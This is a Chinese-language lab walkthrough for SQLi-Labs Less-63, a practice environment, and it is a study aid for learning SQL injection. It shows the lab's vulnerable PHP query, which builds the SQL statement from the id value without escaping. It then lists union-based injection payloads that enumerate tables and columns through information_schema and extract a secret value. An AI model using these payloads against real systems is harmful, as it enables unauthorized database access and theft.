# SQLi-Labs Less-63 Challenge-10 通关笔记

> Challenge-10 = **单引号**，没有报错输出。

---

## 一、基本信息

| 项目 | 内容 |
| --- | --- |
| 关卡 | Less-63 (Challenge-10) |
| 地址 | `http://localhost/sqli-labs/Less-63/` |
| 闭合 | **`'`** |
| 报错 | ❌ 没有 |
| 限制 | 10 次 |

---

## 二、后台代码

```php
$sql = "SELECT * FROM security.users WHERE id='$id' LIMIT 0,1";
```

---

## 三、payload

```
?id=-1' union select 0,2,3 -- 
?id=-1' union select 0,database(),3 -- 
?id=-1' union select 0,group_concat(table_name),3
from information_schema.tables where table_schema=database() -- 
?id=-1' union select 0,group_concat(column_name),3
from information_schema.columns where table_name='<表名>' and table_schema=database() -- 
?id=-1' union select 0,<secret_XXXX>,3 from <表名> -- 
```

---

## 四、踩坑

- 没有报错
- 第一列给 0

---

## 五、总结

| 要点 | 内容 |
| --- | --- |
| 闭合 | `'` |
| 手法 | union |
